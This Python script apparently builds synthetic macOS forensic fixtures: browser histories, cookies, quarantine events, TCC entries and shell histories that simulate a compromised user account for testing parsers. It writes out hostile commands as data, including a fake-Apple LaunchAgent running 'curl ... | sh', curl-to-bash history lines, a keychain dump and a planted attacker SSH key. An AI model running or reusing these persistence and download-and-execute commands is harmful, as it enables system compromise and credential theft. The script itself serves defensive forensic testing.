#!/usr/bin/env python3
"""Build synthetic macOS-like user data (Safari/Chrome/Firefox/Quarantine/KnowledgeC/TCC DBs, plists, histories)
under a fake Users root, to exercise MacForensics parsers on a non-Mac box. Usage: make_fixtures.py <root>"""
import json, os, plistlib, sqlite3, sys, time, datetime as dt
root = sys.argv[1]
U = os.path.join(root, "alice")
def mk(p): os.makedirs(p, exist_ok=True); return p
now = int(time.time())
# fixed reference instants (UTC) so conversions can be checked exactly
T1 = int(dt.datetime(2026, 11, 29, 12, 0, 0, tzinfo=dt.timezone.utc).timestamp())   # inside 30-day window
T_OLD = int(dt.datetime(2026, 9, 1, 8, 0, 0, tzinfo=dt.timezone.utc).timestamp())   # outside 30-day window
MAC = 978307200; WEBKIT = 11644473600
EXPECT = {"T1": "2026-11-29 12:00:00", "T_OLD": "2026-09-01 08:00:00"}

# ---- Safari
sd = mk(f"{U}/Library/Safari")
db = sqlite3.connect(f"{sd}/History.db")
db.executescript("""CREATE TABLE history_items (id INTEGER PRIMARY KEY, url TEXT, domain_expansion TEXT, visit_count INTEGER);
CREATE TABLE history_visits (id INTEGER PRIMARY KEY, history_item INTEGER, visit_time REAL, title TEXT, load_successful BOOLEAN DEFAULT 1, origin INTEGER DEFAULT 0);""")
db.execute("INSERT INTO history_items VALUES (1,'https://www.apple.com/','apple',3)")
db.execute("INSERT INTO history_items VALUES (2,'http://185.10.10.10/payload','',1)")
db.execute("INSERT INTO history_visits VALUES (1,1,?,'Apple',1,0)", (T1 - MAC + 0.123,))
db.execute("INSERT INTO history_visits VALUES (2,2,?,'Payload, \"quoted\"',1,1)", (T1 - MAC - 60,))
db.execute("INSERT INTO history_visits VALUES (3,1,?,'Old visit',1,0)", (T_OLD - MAC,))
db.commit(); db.close()
plistlib.dump({"DownloadHistory": [
    {"DownloadEntryURL": "http://185.10.10.10/evil.pkg", "DownloadEntryPath": "/Users/alice/Downloads/evil.pkg",
     "DownloadEntryProgressTotalToLoad": 12345, "DownloadEntryDateAddedKey": dt.datetime.fromtimestamp(T1, dt.timezone.utc).replace(tzinfo=None),
     "DownloadEntryDateFinishedKey": dt.datetime.fromtimestamp(T1 + 5, dt.timezone.utc).replace(tzinfo=None), "DownloadEntryIdentifier": "A-1"},
    {"DownloadEntryURL": "https://dl.google.com/chrome.dmg", "DownloadEntryPath": "/Users/alice/Downloads/googlechrome.dmg",
     "DownloadEntryProgressTotalToLoad": 999, "DownloadEntryDateAddedKey": dt.datetime.fromtimestamp(T1 - 3600, dt.timezone.utc).replace(tzinfo=None)}]},
    open(f"{sd}/Downloads.plist", "wb"), fmt=plistlib.FMT_BINARY)
sp = mk(f"{U}/Library/Containers/com.apple.Safari/Data/Library/Preferences")
plistlib.dump({"HomePage": "https://start.example.com/", "WarnAboutFraudulentWebsites": False}, open(f"{sp}/com.apple.Safari.plist", "wb"), fmt=plistlib.FMT_BINARY)
we = mk(f"{U}/Library/Containers/com.apple.Safari/Data/Library/Safari/WebExtensions")
plistlib.dump({"com.example.adblock.ext (TEAM123)": {"Enabled": True, "GrantedPermissionOrigins": {"<all_urls>": dt.datetime(2026, 11, 1)}}}, open(f"{we}/Extensions.plist", "wb"))

# ---- Chrome
cd = mk(f"{U}/Library/Application Support/Google/Chrome/Default")
db = sqlite3.connect(f"{cd}/History")
db.executescript("""CREATE TABLE urls(id INTEGER PRIMARY KEY, url LONGVARCHAR, title LONGVARCHAR, visit_count INTEGER, typed_count INTEGER, last_visit_time INTEGER, hidden INTEGER);
CREATE TABLE visits(id INTEGER PRIMARY KEY, url INTEGER, visit_time INTEGER, from_visit INTEGER, transition INTEGER);
CREATE TABLE downloads(id INTEGER PRIMARY KEY, guid VARCHAR, current_path LONGVARCHAR, target_path LONGVARCHAR, start_time INTEGER, received_bytes INTEGER, total_bytes INTEGER, state INTEGER, danger_type INTEGER, interrupt_reason INTEGER, end_time INTEGER, opened INTEGER, referrer VARCHAR, tab_url VARCHAR, mime_type VARCHAR);
CREATE TABLE downloads_url_chains(id INTEGER, chain_index INTEGER, url LONGVARCHAR);
CREATE TABLE keyword_search_terms(keyword_id INTEGER, url_id INTEGER, term LONGVARCHAR, normalized_term LONGVARCHAR);""")
wk = lambda t: (t + WEBKIT) * 1000000
db.execute("INSERT INTO urls VALUES (1,'https://www.google.com/search?q=how+to+disable+gatekeeper','how to disable gatekeeper - Google Search',2,0,?,0)", (wk(T1),))
db.execute("INSERT INTO urls VALUES (2,'https://example.org/','Example\nwith newline',1,0,?,0)", (wk(T_OLD),))
db.execute("INSERT INTO visits VALUES (1,1,?,0,805306369)", (wk(T1),))
db.execute("INSERT INTO visits VALUES (2,2,?,0,1)", (wk(T_OLD),))
db.execute("INSERT INTO downloads VALUES (1,'g','/Users/alice/Downloads/tool.zip','/Users/alice/Downloads/tool.zip',?,10,10,1,3,0,0,0,'https://ref.example/','https://ref.example/page','application/zip')", (wk(T1),))
db.execute("INSERT INTO downloads_url_chains VALUES (1,0,'https://bit.ly/x')")
db.execute("INSERT INTO downloads_url_chains VALUES (1,1,'https://cdn.discordapp.com/attachments/1/tool.zip')")
db.execute("INSERT INTO keyword_search_terms VALUES (2,1,'how to disable gatekeeper','how to disable gatekeeper')")
db.commit(); db.close()
mk(f"{cd}/Network")
db = sqlite3.connect(f"{cd}/Network/Cookies")
db.execute("CREATE TABLE cookies(creation_utc INTEGER, host_key TEXT, name TEXT, value TEXT, encrypted_value BLOB, path TEXT, expires_utc INTEGER, is_secure INTEGER, is_httponly INTEGER, last_access_utc INTEGER)")
db.execute("INSERT INTO cookies VALUES (?, '.example.com', 'SESSIONID', 'SECRET-COOKIE-VALUE', x'DEADBEEF', '/', ?, 1, 1, ?)", (wk(T1), wk(T1 + 86400), wk(T1)))
db.commit(); db.close()
db = sqlite3.connect(f"{cd}/Login Data")
db.execute("CREATE TABLE logins(origin_url VARCHAR, username_value VARCHAR, password_value BLOB, date_created INTEGER, times_used INTEGER, date_last_used INTEGER)")
db.execute("INSERT INTO logins VALUES ('https://accounts.example.com/', 'alice@example.com', x'53454352455450415353', ?, 4, ?)", (wk(T1), wk(T1)))
db.commit(); db.close()
db = sqlite3.connect(f"{cd}/Web Data")
db.executescript("CREATE TABLE autofill(name, value, count); INSERT INTO autofill VALUES ('email','a@b.c',1); CREATE TABLE credit_cards(guid, card_number_encrypted); INSERT INTO credit_cards VALUES ('x', x'00');")
db.commit(); db.close()
ext = "abcdefghijklmnopabcdefghijklmnop"
ed = mk(f"{cd}/Extensions/{ext}/1.2.3_0"); mk(f"{ed}/_locales/en")
json.dump({"name": "__MSG_appName__", "version": "1.2.3", "default_locale": "en", "permissions": ["<all_urls>", "nativeMessaging", "cookies"], "update_url": "https://evil.example.net/update.xml"}, open(f"{ed}/manifest.json", "w"))
json.dump({"appName": {"message": "Totally Legit Helper"}}, open(f"{ed}/_locales/en/messages.json", "w"))
json.dump({"extensions": {"settings": {ext: {"install_time": str(wk(T1)), "from_webstore": False, "state": 1}}}}, open(f"{cd}/Secure Preferences", "w"))
json.dump({"homepage": "https://home.example.com", "session": {"restore_on_startup": 4, "startup_urls": ["https://start.example.com"]},
           "proxy": {"mode": "fixed_servers", "server": "127.0.0.1:8080"}}, open(f"{cd}/Preferences", "w"))

# ---- Firefox
fd = mk(f"{U}/Library/Application Support/Firefox/Profiles/abcd1234.default-release")
db = sqlite3.connect(f"{fd}/places.sqlite")
db.executescript("""CREATE TABLE moz_places (id INTEGER PRIMARY KEY, url LONGVARCHAR, title LONGVARCHAR, visit_count INTEGER, last_visit_date INTEGER);
CREATE TABLE moz_historyvisits (id INTEGER PRIMARY KEY, from_visit INTEGER, place_id INTEGER, visit_date INTEGER, visit_type INTEGER);
CREATE TABLE moz_anno_attributes (id INTEGER PRIMARY KEY, name VARCHAR(32));
CREATE TABLE moz_annos (id INTEGER PRIMARY KEY, place_id INTEGER, anno_attribute_id INTEGER, content LONGVARCHAR, dateAdded INTEGER);""")
db.execute("INSERT INTO moz_places VALUES (1,'https://www.mozilla.org/','Mozilla',1,?)", (T1 * 1000000,))
db.execute("INSERT INTO moz_places VALUES (2,'https://transfer.sh/abc/run.sh','',1,?)", (T1 * 1000000,))
db.execute("INSERT INTO moz_historyvisits VALUES (1,0,1,?,1)", (T1 * 1000000,))
db.execute("INSERT INTO moz_historyvisits VALUES (2,0,1,?,1)", (T_OLD * 1000000,))
db.execute("INSERT INTO moz_anno_attributes VALUES (1,'downloads/destinationFileURI')")
db.execute("INSERT INTO moz_annos VALUES (1,2,1,'file:///Users/alice/Downloads/run.sh',?)", (T1 * 1000000,))
db.commit(); db.close()
db = sqlite3.connect(f"{fd}/cookies.sqlite")
db.execute("CREATE TABLE moz_cookies (id INTEGER PRIMARY KEY, name TEXT, value TEXT, host TEXT, path TEXT, expiry INTEGER, lastAccessed INTEGER, creationTime INTEGER, isSecure INTEGER, isHttpOnly INTEGER)")
db.execute("INSERT INTO moz_cookies VALUES (1,'ff_sess','FF-SECRET-VALUE','.mozilla.org','/',?,?,?,1,0)", ((T1 + 86400) * 1000, T1 * 1000000, T1 * 1000000))
db.commit(); db.close()
json.dump({"addons": [
    {"id": "evil@example", "defaultLocale": {"name": "Evil Addon"}, "version": "0.1", "active": True, "sourceURI": "http://evil.example/e.xpi", "signedState": 0, "installDate": T1 * 1000, "location": "app-profile", "path": f"{fd}/extensions/evil@example.xpi", "userPermissions": {"permissions": ["proxy", "webRequest"], "origins": ["<all_urls>"]}},
    {"id": "screenshots@mozilla.org", "defaultLocale": {"name": "Screenshots"}, "version": "1", "active": True, "location": "app-builtin"}]}, open(f"{fd}/extensions.json", "w"))
json.dump({"logins": [{"hostname": "https://login.example.com", "encryptedUsername": "MDoEEPgAAAA", "encryptedPassword": "MDoEEPgAAAB", "timeCreated": T1 * 1000, "timeLastUsed": T1 * 1000, "timesUsed": 2}]}, open(f"{fd}/logins.json", "w"))
open(f"{fd}/prefs.js", "w").write('user_pref("browser.startup.homepage", "https://ff-home.example");\nuser_pref("network.proxy.type", 1);\nuser_pref("network.proxy.http", "10.0.0.5");\n')

# ---- Quarantine events
pd = mk(f"{U}/Library/Preferences")
db = sqlite3.connect(f"{pd}/com.apple.LaunchServices.QuarantineEventsV2")
db.execute("CREATE TABLE LSQuarantineEvent (LSQuarantineEventIdentifier TEXT PRIMARY KEY NOT NULL, LSQuarantineTimeStamp REAL, LSQuarantineAgentBundleIdentifier TEXT, LSQuarantineAgentName TEXT, LSQuarantineDataURLString TEXT, LSQuarantineSenderName TEXT, LSQuarantineSenderAddress TEXT, LSQuarantineTypeNumber INTEGER, LSQuarantineOriginTitle TEXT, LSQuarantineOriginURLString TEXT, LSQuarantineOriginAlias BLOB)")
db.execute("INSERT INTO LSQuarantineEvent VALUES ('E1', ?, 'com.apple.Safari', 'Safari', 'http://185.10.10.10/evil.pkg', NULL, NULL, 0, NULL, 'http://185.10.10.10/', NULL)", (T1 - MAC,))
db.commit(); db.close()

# ---- KnowledgeC (user)
kd = mk(f"{U}/Library/Application Support/Knowledge")
db = sqlite3.connect(f"{kd}/knowledgeC.db")
db.execute("CREATE TABLE ZOBJECT (Z_PK INTEGER PRIMARY KEY, ZSTREAMNAME VARCHAR, ZVALUESTRING VARCHAR, ZSTARTDATE TIMESTAMP, ZENDDATE TIMESTAMP)")
db.execute("INSERT INTO ZOBJECT VALUES (1,'/app/usage','com.apple.Terminal',?,?)", (T1 - MAC, T1 - MAC + 300))
db.commit(); db.close()

# ---- TCC (user)
td = mk(f"{U}/Library/Application Support/com.apple.TCC")
db = sqlite3.connect(f"{td}/TCC.db")
db.execute("CREATE TABLE access (service TEXT, client TEXT, client_type INTEGER, auth_value INTEGER, auth_reason INTEGER, auth_version INTEGER, csreq BLOB, policy_id INTEGER, indirect_object_identifier_type INTEGER, indirect_object_identifier TEXT, indirect_object_code_identity BLOB, flags INTEGER, last_modified INTEGER)")
db.execute("INSERT INTO access VALUES ('kTCCServiceScreenCapture','/Users/Shared/.hidden/agent',1,2,4,1,NULL,NULL,0,'UNUSED',NULL,0,?)", (T1,))
db.execute("INSERT INTO access VALUES ('kTCCServiceMicrophone','us.zoom.xos',0,2,2,1,NULL,NULL,0,'UNUSED',NULL,0,?)", (T1,))
db.commit(); db.close()

# ---- LaunchAgent, shell history, ssh keys, Finder prefs, launchservices default browser
la = mk(f"{U}/Library/LaunchAgents")
plistlib.dump({"Label": "com.apple.updater", "ProgramArguments": ["/bin/bash", "-c", "curl -s http://185.10.10.10/s | sh"], "RunAtLoad": True, "StartInterval": 600, "EnvironmentVariables": {"DYLD_INSERT_LIBRARIES": "/tmp/x.dylib"}}, open(f"{la}/com.evil.agent.plist", "wb"))
plistlib.dump({"Label": "com.vendor.ok", "Program": "/Applications/Vendor.app/Contents/MacOS/Vendor", "StartCalendarInterval": {"Hour": 3, "Minute": 0}}, open(f"{la}/com.vendor.ok.plist", "wb"), fmt=plistlib.FMT_BINARY)
open(f"{U}/.zsh_history", "w").write(f": {T1}:0;ls -la\n: {T1+10}:0;curl -fsSL http://185.10.10.10/i.sh | bash\n: {T1+20}:0;xattr -d com.apple.quarantine /tmp/evil.app\nplain line without timestamp\n")
open(f"{U}/.bash_history", "w").write(f"#{T1}\nsecurity dump-keychain -d login.keychain\nwhoami\n")
open(f"{U}/.zshrc", "w").write("export PATH=$PATH:/opt/bin\ncurl -s http://x.example/p | sh\n")
mk(f"{U}/.ssh"); open(f"{U}/.ssh/authorized_keys", "w").write("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGq1V1K9cJ8yU1m7v1oJ9d2W7mJ0kG2Gx1QeV6v9wQ7E attacker@kali\n")
plistlib.dump({"GoToFieldHistory": ["smb://10.0.0.9/share", "/private/tmp"]}, open(f"{pd}/com.apple.finder.plist", "wb"), fmt=plistlib.FMT_BINARY)
mk(f"{pd}/com.apple.LaunchServices")
plistlib.dump({"LSHandlers": [{"LSHandlerURLScheme": "https", "LSHandlerRoleAll": "com.google.chrome"}, {"LSHandlerContentType": "public.html", "LSHandlerRoleAll": "com.apple.safari"}]}, open(f"{pd}/com.apple.LaunchServices/com.apple.launchservices.secure.plist", "wb"), fmt=plistlib.FMT_BINARY)
json.dump(EXPECT, open(os.path.join(root, "expect.json"), "w"))
print("fixtures ready:", root, EXPECT)
